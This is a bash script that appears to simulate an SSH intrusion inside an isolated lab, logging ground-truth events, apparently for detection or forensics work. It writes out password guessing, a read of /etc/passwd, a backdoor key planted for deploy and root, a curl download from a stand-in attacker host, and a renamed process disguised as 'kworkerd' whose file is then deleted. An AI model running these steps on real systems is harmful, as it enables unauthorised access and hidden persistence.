#!/bin/bash
# Runs in the attacker container. Every "tool" here is ssh or a renamed sleep.
set -eu
. /lab/lib/guard.sh 2>/dev/null || { echo "REFUSED: runs only inside the hosttrace lab" >&2; exit 97; }
try() { sshpass -p "$2" ssh -b "$ATTACKER_IP" "${SSH_OPTS[@]}" -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 "$1@$TARGET_IP" true 2>/dev/null || true; }

truth "password guessing starts from $ATTACKER_IP"
for pw in 123456 password admin letmein qwerty; do
  for user in root admin test oracle deploy; do try "$user" "$pw" & done; wait
done
truth "correct password for deploy found from $ATTACKER_IP"
ssh-keygen -q -t ed25519 -N '' -C 'support@localhost' -f /root/evil
PUB=$(cat /root/evil.pub)
SSHPASS="$LAB_WEAK_PASSWORD" session "$ATTACKER_IP" -o PubkeyAuthentication=no "deploy@$TARGET_IP" <<CMDS
id
uname -a
cat /etc/passwd
mkdir -p ~/.ssh && echo '$PUB' >> ~/.ssh/authorized_keys
echo '$LAB_WEAK_PASSWORD' | sudo -S sh -c "mkdir -p /root/.ssh; echo '$PUB' >> /root/.ssh/authorized_keys"
curl -m 3 -o /dev/shm/.x http://files.attacker.invalid/kit.tgz
exit
CMDS
truth "attacker key added for deploy and root"
sleep 2
truth "return visit as root with the key from $ATTACKER_IP2"
session "$ATTACKER_IP2" -i /root/evil "root@$TARGET_IP" <<'CMDS'
mkdir -p /var/tmp/.cache
cp /bin/sleep /var/tmp/.cache/kworkerd
nohup /var/tmp/.cache/kworkerd 86400 >/dev/null 2>&1 &
sleep 1
rm -rf /var/tmp/.cache
exit
CMDS
truth "stand-in program (a renamed sleep) left running, its file deleted"
